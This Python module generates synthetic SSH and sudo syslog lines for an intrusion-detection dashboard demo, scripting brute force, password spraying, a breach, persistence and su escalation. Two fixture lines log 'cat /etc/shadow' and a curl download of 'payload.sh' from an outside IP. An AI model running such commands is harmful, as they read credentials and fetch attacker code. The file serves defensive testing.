"""Demo mode: generates a realistic attack scenario so the dashboard shows real
detections immediately - no need to attack your own machine.

Scenario timeline (spread over the last ~2 hours):
  1. Normal background activity (legit logins, sudo use)
  2. Username enumeration scan from 45.155.204.17
  3. SSH brute-force wave from 45.155.204.17 (40+ failed passwords)
  4. A second brute-force source 103.86.48.9 targeting root
  5. Successful breach: 'admin' login from the brute-forcing IP
  6. Post-breach: failed sudo attempts, suspicious sudo command
  7. Off-hours successful login from a new IP
  8. Scanner touch: connection flood + no-ident probes from 185.156.72.44
  9. Password spray: one password against 10 accounts from 91.214.124.6
  10. Persistence: attacker creates a 'backup2' account, adds it to sudo, installs cron
  11. Privilege escalation: failed su attempts, then admin becomes root via su

`--live` replays the scenario in real time (compressed) so you can watch the
dashboard react.
"""

from __future__ import annotations

import random
import time
from datetime import datetime, timedelta

HOST = "kali"
ATTACKER_A = "45.155.204.17"
ATTACKER_B = "103.86.48.9"
LEGIT_IP = "192.168.1.15"
NEW_IP = "197.35.88.120"

COMMON_USERNAMES = ["admin", "test", "oracle", "postgres", "ftpuser", "guest",
                    "ubuntu", "pi", "mysql", "git", "www-data", "backup"]


def _syslog(ts: datetime, proc: str, msg: str, pid: int | None = None) -> str:
    stamp = ts.strftime("%b %d %H:%M:%S")
    return f"{stamp} {HOST} {proc}[{pid or random.randint(1000, 9000)}]: {msg}"


def build_scenario(base: datetime | None = None) -> list[str]:
    """Return the full demo log (oldest first)."""
    base = base or datetime.now()
    lines: list[str] = []

    def at(minutes_ago: float) -> datetime:
        return base - timedelta(minutes=minutes_ago)

    # ---- 1. normal activity, 2 hours ago ----
    for i, (user, ip) in enumerate([("mina", LEGIT_IP), ("mina", LEGIT_IP)]):
        t = at(120 - i * 4)
        lines.append(_syslog(t, "sshd",
            f"Accepted password for {user} from {ip} port {51000 + i} ssh2"))
        lines.append(_syslog(t, "sudo",
            f"   {user} : TTY=pts/0 ; PWD=/home/{user} ; USER=root ; "
            f"COMMAND=/usr/bin/apt update"))

    # occasional background noise: a couple of isolated failed logins
    lines.append(_syslog(at(95), "sshd",
        f"Failed password for mina from {LEGIT_IP} port 51220 ssh2"))
    lines.append(_syslog(at(80), "sshd",
        f"Accepted password for mina from {LEGIT_IP} port 51221 ssh2"))

    # ---- 2. username enumeration from attacker A, 55 min ago ----
    t0 = 55
    for i, user in enumerate(COMMON_USERNAMES[:6]):
        lines.append(_syslog(at(t0 - i * 0.2), "sshd",
            f"Invalid user {user} from {ATTACKER_A} port {40000 + i}"))

    # ---- 3. brute-force wave from attacker A, 40 min ago ----
    t0 = 40
    targets = ["admin", "root", "mina", "test", "ubuntu", "admin", "admin"]
    port = 44200
    n = 0
    for wave in range(5):                      # 5 waves x 8 tries
        for i in range(8):
            user = targets[(wave + i) % len(targets)]
            t = at(t0 - (wave * 8 + i) * 0.25)
            if user in ("test", "ubuntu") and i % 3 == 0:
                lines.append(_syslog(t, "sshd",
                    f"Invalid user {user} from {ATTACKER_A} port {port}"))
            else:
                lines.append(_syslog(t, "sshd",
                    f"Failed password for {user} from {ATTACKER_A} port {port} ssh2"))
            port += 1
            n += 1

    # ---- 4. second attacker hammering root, 20 min ago ----
    for i in range(7):
        t = at(20 - i * 0.3)
        lines.append(_syslog(t, "sshd",
            f"Failed password for root from {ATTACKER_B} port {53000 + i} ssh2"))

    # ---- 5. breach: success from attacker A, 10 min ago ----
    t = at(10)
    lines.append(_syslog(t, "sshd",
        f"Failed password for admin from {ATTACKER_A} port 45500 ssh2"))
    lines.append(_syslog(t, "sshd",
        f"Failed password for admin from {ATTACKER_A} port 45501 ssh2"))
    lines.append(_syslog(at(9.8), "sshd",
        f"Accepted password for admin from {ATTACKER_A} port 45502 ssh2"))

    # ---- 6. post-breach activity, 8 min ago ----
    lines.append(_syslog(at(8), "sudo",
        "   admin : 3 incorrect password attempts ; TTY=pts/2 ; "
        "PWD=/home/admin ; USER=root ; COMMAND=/bin/cat /etc/shadow"))
    lines.append(_syslog(at(7.5), "sudo",
        "   admin : TTY=pts/2 ; PWD=/home/admin ; USER=root ; "
        "COMMAND=/usr/bin/curl http://185.220.101.4/payload.sh -o /tmp/p.sh"))

    # ---- 7. off-hours login from a brand-new IP, 3 min ago ----
    t = at(3)
    lines.append(_syslog(t.replace(hour=3, minute=17), "sshd",
        f"Accepted password for mina from {NEW_IP} port 52200 ssh2"))

    # ---- 8. scanner touch, 50 min ago: connection flood + no-ident probes ----
    SCANNER = "185.156.72.44"
    for i in range(24):
        lines.append(_syslog(at(50 - i * 0.05), "sshd",
            f"Connection from {SCANNER} port {60000 + i}"))
    for i in range(4):
        lines.append(_syslog(at(48.9 - i * 0.05), "sshd",
            f"Did not receive identification string from {SCANNER} port {60100 + i}"))

    # ---- 9. password spray from 91.214.124.6, 30 min ago: 1 password x 10 users ----
    SPRAYER = "91.214.124.6"
    for i, user in enumerate(["mina", "admin", "root", "test", "ubuntu", "oracle",
                              "postgres", "git", "backup", "www-data"]):
        lines.append(_syslog(at(30 - i * 0.2), "sshd",
            f"Failed password for {user} from {SPRAYER} port {47000 + i} ssh2"))
    lines.append(_syslog(at(28), "sshd",
        f"error: maximum authentication attempts exceeded for root from {SPRAYER} port 47100 ssh2 [preauth]"))

    # ---- 10. persistence after the breach, 6 min ago ----
    lines.append(_syslog(at(6), "useradd",
        "new user: name=backup2, UID=1002, GID=1002, home=/home/backup2, shell=/bin/bash"))
    lines.append(_syslog(at(5.8), "usermod",
        "add 'backup2' to group 'sudo'"))
    lines.append(_syslog(at(5.6), "crontab",
        "(root) REPLACE (root)"))
    lines.append(_syslog(at(5.4), "passwd",
        "password for 'backup2' changed by 'root'"))

    # ---- 11. privilege escalation: su attempts then success, 4 min ago ----
    for i in range(3):
        lines.append(_syslog(at(4 - i * 0.1), "su",
            "pam_unix(su:auth): authentication failure; logname=admin uid=1001 "
            "euid=0 tty=pts/2 ruser=admin rhost= user=root"))
    lines.append(_syslog(at(3.6), "su",
        "Successful su for root by admin"))

    # chronological order (the off-hours event is artificially dated)
    return lines


def run_demo(engine, live: bool = False):
    lines = build_scenario()
    if not live:
        engine.process_text("\n".join(lines))
        return len(lines)
    # live replay: compress to ~60 seconds total
    delay = 60.0 / max(len(lines), 1)
    for line in lines:
        engine.process_line(line)
        time.sleep(delay)
    return len(lines)
